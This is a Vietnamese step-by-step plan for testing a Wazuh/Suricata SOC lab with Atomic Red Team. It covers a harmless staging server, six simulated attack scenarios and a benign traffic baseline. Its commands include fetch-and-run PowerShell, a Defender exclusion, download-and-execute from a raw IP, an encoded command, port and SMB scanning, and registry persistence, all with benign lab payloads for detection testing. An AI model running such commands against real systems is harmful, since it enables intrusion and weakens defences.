# Kế hoạch Thực nghiệm Mốc 5 (Atomic Red Team & Cross-Correlation — Cách A)

Tài liệu này hướng dẫn tối ưu RAM máy ảo, dựng Staging Server vô hại trên Máy Host (Cách A), chạy 6 kịch bản tấn công chuẩn hóa + 1 kịch bản lưu lượng nền hợp lệ (Benign Baseline), và thu thập bằng chứng để tính các chỉ số đánh giá định lượng cho Mốc 6.

Mỗi bước ghi rõ máy thực hiện:
- **`[Máy Host - Windows]`**
- **`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`**
- **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**

---

## 1. Tối ưu RAM cho 3 Máy ảo (Giải phóng RAM cho Máy Host)

Trước khi chạy các bài test dài, có thể hạ RAM các VM về mức an toàn sau (tắt hẳn các VM trước khi chỉnh trong VirtualBox **Settings -> System -> Motherboard**):

| Máy ảo | RAM cũ | RAM đề xuất mới | Giải phóng | Ghi chú ổn định |
| :--- | :---: | :---: | :---: | :--- |
| `pfSense-FW` | `1536 MB` | **`768 MB`** (hoặc `1024 MB`) | `512–768 MB` | Đang chạy `Auto (UFS)`, không bật dịch vụ nặng trên pfSense |
| `Ubuntu-Wazuh-SOC` | `6144 MB` | **`4608 MB`** (hoặc `4096 MB`) | `1536–2048 MB` | Đã có `/swapfile` `2.0 GiB` và `detect.profile: low`; nếu hạ xuống `4096 MB`, đặt JVM heap Indexer về `1 GB` (hướng dẫn ngay bên dưới) |
| `WIN10-VICTIM` | `4096 MB` | **`3072 MB`** | `1024 MB` | Đủ chạy Sysmon64 + Wazuh Agent + PowerShell + Atomic Red Team |
| **Tổng cộng** | **`11.5 GB`** | **`~8.0–8.5 GB`** | **`~3.0–3.5 GB`** | Khởi động `pfSense-FW` và `Ubuntu-Wazuh-SOC` bằng **Headless Start** để tiết kiệm thêm RAM/VRAM của giao diện |

### Tùy chọn giới hạn JVM Heap cho Wazuh Indexer nếu hạ Ubuntu xuống `4096 MB`

**`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`**:

```bash
free -h
sudo cat /etc/wazuh-indexer/jvm.options | grep -E "^-Xms|^-Xmx"
# Nếu đang đặt quá 1g (hoặc auto), cố định -Xms1g / -Xmx1g để nhường RAM cho Suricata & DFIR Receiver:
sudo cp /etc/wazuh-indexer/jvm.options /etc/wazuh-indexer/jvm.options.bak
sudo sed -i 's/^-Xms.*/-Xms1g/' /etc/wazuh-indexer/jvm.options
sudo sed -i 's/^-Xmx.*/-Xmx1g/' /etc/wazuh-indexer/jvm.options
sudo systemctl restart wazuh-indexer
```

---

## 2. Cài đặt Tối giản Atomic Red Team & Chụp Snapshot trước Test

1. **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`** (PowerShell **Run as Administrator**):
   - Cài đặt module `invoke-atomicredteam` và thư mục `C:\AtomicRedTeam\atomics` cho các kỹ thuật trọng tâm (`T1059.001`, `T1547.001`, `T1105`, `T1087`):

```powershell
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force
```

   - Nếu thư mục `C:\AtomicRedTeam` bị Windows Defender cảnh báo khi tải bộ script test, thêm exclusion cho thư mục test:

```powershell
Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"
```

2. **`[Máy Host - Windows]`** Tắt gọn 3 VM và chụp cặp Snapshot trung gian **`Wazuh_M5_Rules_Ready`** và **`Win10_M5_Atomic_Ready`** để có thể revert sạch sau khi kết thúc từng nhóm test.

---

## 3. Dựng Staging Server Vô hại trên Máy Host (Cách A)

Từ `WIN10-VICTIM` qua NAT VirtualBox của pfSense (`em0`), địa chỉ `10.0.2.2` trỏ về loopback của Máy Host Windows. Vì `10.0.2.2` nằm ngoài `HOME_NET` (`192.168.10.0/24,192.168.99.0/24`), Suricata nhận chuẩn lưu lượng này là **`$EXTERNAL_NET`** và **`Raw IPv4 Host`**, không mở cổng ra Internet ngoài và không phụ thuộc web công cộng.

### 3.1. Chuẩn bị thư mục Staging tạm trên **`[Máy Host - Windows]`**

Mở PowerShell tại `D:\AutoDFIR-SOAR` (sử dụng thư mục tạm trong `%TEMP%\autodfir_m5_stage` để không làm bẩn repo):

```powershell
$stageDir = Join-Path $env:TEMP "autodfir_m5_stage"
New-Item -ItemType Directory -Path $stageDir -Force | Out-Null

@'
$AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"
Write-Output "Staging payload executed in PID $PID"
Start-Sleep -Seconds 35
'@ | Set-Content -Path (Join-Path $stageDir "stage.ps1") -Encoding ASCII
```

### 3.2. Khởi chạy HTTP Staging Server (cổng `8080`) & TLS Non-Standard Server (cổng `4443`) trên **`[Máy Host - Windows]`**

- **Cửa sổ PowerShell 1 — HTTP Server trên `127.0.0.1:8080`:**

```powershell
python -m http.server 8080 --bind 127.0.0.1 --directory "$env:TEMP\autodfir_m5_stage"
```

- **Cửa sổ PowerShell 2 — TLS Listener tạm trên `127.0.0.1:4443`** (chỉ chạy trong lúc làm Kịch bản 5; dùng `openssl` qua WSL/Git Bash hoặc Python tạo chứng chỉ tự ký nếu có `openssl` trong Git for Windows):

```powershell
$certDir = Join-Path $env:TEMP "autodfir_m5_stage"
$openssl = "C:\Program Files\Git\usr\bin\openssl.exe"
& $openssl req -x509 -newkey rsa:2048 -keyout "$certDir\key.pem" -out "$certDir\cert.pem" -days 1 -nodes -subj "/CN=m5-c2-sim.local"
python -c "import ssl, socket; ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain(r'$certDir\cert.pem', r'$certDir\key.pem'); s = socket.socket(); s.bind(('127.0.0.1', 4443)); s.listen(5); print('TLS listening on 127.0.0.1:4443'); [c.close() for c, _ in iter(lambda: (ctx.wrap_socket(s.accept()[0], server_side=True), None), None)]"
```

---

## 4. Kịch bản Thực nghiệm Mốc 5

Ghi lại thời gian bắt đầu phiên test (`Get-Date -Format o`) để tiện lọc log khi thu thập bằng chứng.

### Nhóm A — 6 Kịch bản Tấn công Chuẩn hóa (trên **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**)

> **Lưu ý quan trọng:** Sau các kịch bản kích hoạt Active Response (`100100` hoặc `100300`), endpoint sẽ bị cô lập mạng ngoài. Hãy kiểm tra log + xác nhận báo cáo Telegram rồi chạy `C:\DFIR_Tools\dfir-unisolate.ps1` (Run as Administrator) trước khi chuyển sang kịch bản kế tiếp.

1. **Kịch bản 1 — Hồi quy `100100` (`T1059.001`) qua hạ tầng VLAN mới:**
   - Mục tiêu: Chứng minh chuỗi Mốc 3 hoạt động trọn vẹn khi đi qua `pfSense` (`192.168.10.10 -> 192.168.99.10:8000`).

```powershell
powershell.exe -NoProfile -EncodedCommand JABBAHUAdABvAEQAZgBpAHIATQBhAHIAawBlAHIAIAA9ACAAIgBBAFUAVABPAEQARgBJAFIAXwBTAE0ATwBLAEUAXwBUAEUAUwBUAF8ATQBBAFIASwBFAFIAXwAyADAAMgA2ACIAOwAgAFcAcgBpAHQAZQAtAE8AdQB0AHAAdQB0ACAAIgBNAGEAcgBrAGUAcgAgAGwAbwBhAGQAZQBkACAAaQBuACAAUABJAEQAIAAkAFAASQBEACIAOwAgAFMAdABhAHIAdAAtAFMAbABlAGUAcAAgAC0AUwBlAGMAbwBuAGQAcwAgADMANQA=
```

   - Chờ 40s, xác nhận Telegram + cô lập mạng, rồi chạy `powershell -ExecutionPolicy Bypass -File C:\DFIR_Tools\dfir-unisolate.ps1`.

2. **Kịch bản 2 — Trọng tâm Mốc 5: Cross-Correlation Network + Host (`100300` & `100301`):**
   - Mục tiêu: Tải `stage.ps1` qua HTTP từ Raw IP `10.0.2.2:8080` bằng `Invoke-WebRequest`, sau đó thực thi một bước tiếp nối trong cửa sổ `60` giây để kích hoạt hội tụ Suricata (`9000002`, `9000004`, `9000006`) + Sysmon (`100101`, `100102`) -> **`100300` (Level 12)** -> Active Response cô lập & dump RAM -> YARA khớp `AutoDFIR_LOLBin_Staging_Memory` & `AutoDFIR_Smoke_Test_Marker`.

```powershell
$out = "C:\DFIR_Staging\stage_test.ps1"
Invoke-WebRequest -Uri "http://10.0.2.2:8080/stage.ps1" -OutFile $out -UseBasicParsing
Start-Sleep -Seconds 3
powershell.exe -NoProfile -ExecutionPolicy Bypass -File $out
```

   - Sau khi kiểm chứng cô lập mạng + Telegram + `/var/dfir_evidence/`, chạy `dfir-unisolate.ps1` và xóa tệp test `Remove-Item C:\DFIR_Staging\stage_test.ps1 -Force`.

3. **Kịch bản 3 — Trinh sát Cổng TCP SYN & Quét SMB (`T1046` & `T1021.002`):**
   - Mục tiêu: Kích hoạt Suricata `9000003` (`100203`) và `9000007` (`100207`) mức `level 8` (KHÔNG kích hoạt Active Response vì chưa có sự kiện Sysmon độc hại đi kèm).

```powershell
1..25 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", (3100 + $_), $null, $null) }
Start-Sleep -Seconds 2
1..12 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", 445, $null, $null); Start-Sleep -Milliseconds 100 }
```

4. **Kịch bản 4 — Giả lập DNS Tunneling qua Subdomain Dài (`T1071.004`):**
   - Mục tiêu: Kích hoạt Suricata `9000005` (`100206`).

```powershell
$sub = "aGVsbG9hdXRvZGZpcnNvdXJjZXR1bm5lbHRlc3QyMDI2MTIxMzE1MDAwMA"
Resolve-DnsName -Name "$sub.example.com" -Server 8.8.8.8 -ErrorAction SilentlyContinue
```

5. **Kịch bản 5 — Kết nối TLS trên Cổng Phi tiêu chuẩn (`T1573.002`):**
   - Mục tiêu: Kích hoạt Suricata `9000008` (`100208`) khi kết nối tới `10.0.2.2:4443` và ghi nhận trường `tls.ja3` / `tls.ja4` trong `eve.json`.

```powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
try { Invoke-WebRequest -Uri "https://10.0.2.2:4443/" -UseBasicParsing -TimeoutSec 5 } catch { $_.Exception.Message }
```

6. **Kịch bản 6 — Atomic Red Team Persistence (`T1547.001` — Registry Run Keys):**
   - Mục tiêu: Chạy test chuẩn Atomic Red Team ghi khóa `HKCU\...\CurrentVersion\Run` vô hại để kích hoạt `100103` (`level 8`, `T1547.001`), sau đó dọn sạch bằng `-Cleanup`.

```powershell
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1" -Force
Invoke-AtomicTest T1547.001 -TestNumbers 1 -ShowDetailsBrief
Invoke-AtomicTest T1547.001 -TestNumbers 1
Start-Sleep -Seconds 5
Invoke-AtomicTest T1547.001 -TestNumbers 1 -Cleanup
```

---

### Nhóm B — Kịch bản Lưu lượng Nền Hợp lệ (Benign Baseline — 15 phút)

Chạy trên **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`** (sau khi đã gỡ cô lập và ổn định mạng) để đo **False Positive Rate (FPR)** và xác minh **0 lần cô lập nhầm**:

```powershell
$benignSites = @("http://example.com", "https://www.microsoft.com", "https://learn.microsoft.com")
$benignDomains = @("example.com", "microsoft.com", "ubuntu.com", "github.com")

1..10 | ForEach-Object {
    Get-Process | Select-Object -First 5 | Out-Null
    Get-Service WazuhSvc | Out-Null
    ipconfig | Out-Null
    whoami | Out-Null
    foreach ($d in $benignDomains) { Resolve-DnsName -Name $d -ErrorAction SilentlyContinue | Out-Null }
    Start-Process -FilePath "curl.exe" -ArgumentList "-s -o NUL http://example.com" -Wait -NoNewWindow
    Start-Sleep -Seconds 60
}
```

---

## 5. Thu thập Bằng chứng vào `D:\AutoDFIR-SOAR\m5_evidence\`

Sau khi chạy xong cả Nhóm A và Nhóm B (trước khi tắt máy), lọc toàn bộ dữ liệu phát sinh trong khung giờ test (`<START_UTC>` định dạng `2026-12-13T...`):

1. **`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`**:

```bash
mkdir -p /tmp/m5_evidence
sudo awk '$0 >= "{\"timestamp\":\"2026-12-13"' /var/log/suricata/eve.json | grep '"event_type":"alert"' > /tmp/m5_evidence/eve_m5.jsonl
sudo grep -a "2026-12-13" /var/ossec/logs/alerts/alerts.json | jq -R -c 'fromjson? | select(type=="object")' > /tmp/m5_evidence/wazuh_m5.jsonl
cp /var/dfir_evidence/Case_*/custody_metadata.json /tmp/m5_evidence/ 2>/dev/null || true
# Hoặc copy từng custody_metadata kèm tên case:
for d in /var/dfir_evidence/Case_*; do [ -f "$d/custody_metadata.json" ] && cp "$d/custody_metadata.json" "/tmp/m5_evidence/custody_$(basename "$d").json"; done
{ echo "=== RESOURCES ==="; free -h; df -h /; echo "=== SERVICES ==="; systemctl is-active suricata wazuh-manager dfir-receiver span-nic-setup; } > /tmp/m5_evidence/resources_m5.txt
```

2. **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**: Copy `C:\DFIR_Staging\triage_execution.log` sang Ubuntu hoặc Máy Host.

3. **`[Máy Host - Windows]`**: Kéo toàn bộ về `D:\AutoDFIR-SOAR\m5_evidence\` và chạy script đánh giá:

```powershell
New-Item -ItemType Directory -Path "D:\AutoDFIR-SOAR\m5_evidence" -Force | Out-Null
scp socadmin@192.168.56.10:/tmp/m5_evidence/* D:\AutoDFIR-SOAR\m5_evidence\
python D:\AutoDFIR-SOAR\docs\scripts\eval_m5_metrics.py --evidence-dir D:\AutoDFIR-SOAR\m5_evidence
```
